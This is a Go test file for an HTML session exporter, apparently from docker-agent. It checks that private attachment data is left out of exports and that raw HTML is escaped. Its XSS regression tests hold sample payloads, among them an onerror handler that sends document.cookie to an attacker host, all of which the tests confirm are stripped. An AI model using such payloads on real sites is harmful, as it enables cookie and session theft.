package export

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/docker/docker-agent/pkg/chat"
	"github.com/docker/docker-agent/pkg/session"
)

func TestSessionToFileUserAttachments(t *testing.T) {
	t.Parallel()

	const prompt = "Review <draft> & notes\nplease"
	const escaped = "Review &lt;draft&gt; &amp; notes<br>please"
	payload := []byte("private-binary-921")
	image := chat.MessagePart{Type: chat.MessagePartTypeDocument, Document: &chat.Document{
		Name: "private-photo.jpg", MimeType: "image/jpeg", Source: chat.DocumentSource{InlineData: payload},
	}}
	pdf := chat.MessagePart{Type: chat.MessagePartTypeDocument, Document: &chat.Document{
		Name: "private-report.pdf", MimeType: "application/pdf", Source: chat.DocumentSource{InlineData: payload},
	}}
	for _, test := range []struct {
		name    string
		content string
		parts   []chat.MessagePart
		want    string
	}{
		{name: "plain", content: prompt, want: escaped},
		{name: "attachment only", parts: []chat.MessagePart{pdf}, want: "[PDF × 1]"},
		{
			name: "mixed", content: prompt,
			parts: []chat.MessagePart{
				{Type: chat.MessagePartTypeText, Text: prompt + "\nprivate-inlined-body"},
				image, pdf, image,
				{Type: chat.MessagePartTypeDocument, Document: &chat.Document{
					MimeType: "text/plain", Source: chat.DocumentSource{InlineText: "private-text-body"},
				}},
			},
			want: escaped + "<br>[Image × 2] [PDF × 1]",
		},
		{
			name: "legacy",
			parts: []chat.MessagePart{
				{Type: chat.MessagePartTypeImageURL, ImageURL: &chat.MessageImageURL{URL: "https://private-host.invalid/image"}},
				{Type: chat.MessagePartTypeFile, File: &chat.MessageFile{Path: "/private-dir/report"}},
			},
			want: "[Image × 1] [File × 1]",
		},
	} {
		t.Run(test.name, func(t *testing.T) {
			sess := session.New()
			sess.AddMessage(session.UserMessage(test.content, test.parts...))
			path, err := SessionToFile(sess, "", filepath.Join(t.TempDir(), "session.html"))
			require.NoError(t, err)
			data, err := os.ReadFile(path)
			require.NoError(t, err)
			html := string(data)
			_, body, found := strings.Cut(html, `<div class="whitespace-pre-wrap">`)
			require.True(t, found)
			body, _, found = strings.Cut(body, "</div>")
			require.True(t, found)
			assert.Equal(t, test.want, body)
			if test.content != "" {
				assert.Equal(t, 1, strings.Count(html, "Review"))
			}
			assert.NotContains(t, html, "private-")
			assert.NotContains(t, html, base64.StdEncoding.EncodeToString(payload))
		})
	}
}

// TestRenderMarkdownEscapesRawHTML verifies that the goldmark renderer escapes
// raw HTML in assistant content, preventing stored XSS in exported HTML files.
// This is a regression test for the html.WithUnsafe() removal.
func TestRenderMarkdownEscapesRawHTML(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name    string
		input   string
		mustNot []string
		must    []string
	}{
		{
			name:    "block-level script tag is stripped",
			input:   "<script>alert('xss')</script>",
			mustNot: []string{"<script>", "</script>", "alert("},
		},
		{
			name:    "block-level img onerror is stripped",
			input:   `<img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">`,
			mustNot: []string{"<img", "onerror=", "document.cookie"},
		},
		{
			name:    "inline script tag inside paragraph is stripped",
			input:   "hello <script>doBadStuff()</script> world",
			mustNot: []string{"<script>", "</script>"},
			must:    []string{"hello ", " world"},
		},
		{
			name:    "javascript: links are stripped",
			input:   "[click me](javascript:alert(1))",
			mustNot: []string{"javascript:alert(1)"},
		},
		{
			name: "legitimate markdown still renders",
			input: "# Heading\n\n**bold** and *italic*\n\n" +
				"```go\nfmt.Println(\"hi\")\n```",
			must: []string{"<h1", "<strong>bold</strong>", "<em>italic</em>", "<code"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			out, err := renderMarkdown(tt.input)
			require.NoError(t, err)
			for _, s := range tt.mustNot {
				assert.NotContainsf(t, out, s, "rendered HTML must not contain %q: %s", s, out)
			}
			for _, s := range tt.must {
				assert.Containsf(t, out, s, "rendered HTML must contain %q: %s", s, out)
			}
		})
	}
}

// TestGenerateEscapesAssistantHTML verifies the end-to-end export does not
// emit attacker-controlled raw HTML from assistant messages.
func TestGenerateEscapesAssistantHTML(t *testing.T) {
	t.Parallel()
	data := SessionData{
		Title:     "test",
		CreatedAt: time.Now(),
		Messages: []Message{
			{
				Role:      chat.MessageRoleUser,
				Content:   "hello",
				AgentName: "",
			},
			{
				Role:      chat.MessageRoleAssistant,
				Content:   `<script>alert('xss')</script><img src=x onerror="alert(1)">`,
				AgentName: "agent",
			},
		},
	}

	out, err := Generate(data)
	require.NoError(t, err)

	assert.NotContains(t, out, "<script>alert('xss')</script>")
	assert.NotContains(t, out, "alert('xss')")
	assert.NotContains(t, out, `onerror="alert(1)"`)
}

func TestSanitizeFilenameKeepsValidUTF8(t *testing.T) {
	t.Parallel()

	got := sanitizeFilename(strings.Repeat("あ", 20))

	assert.True(t, utf8.ValidString(got), "invalid UTF-8: %q", got)
	assert.Equal(t, strings.Repeat("あ", 16), got)
}
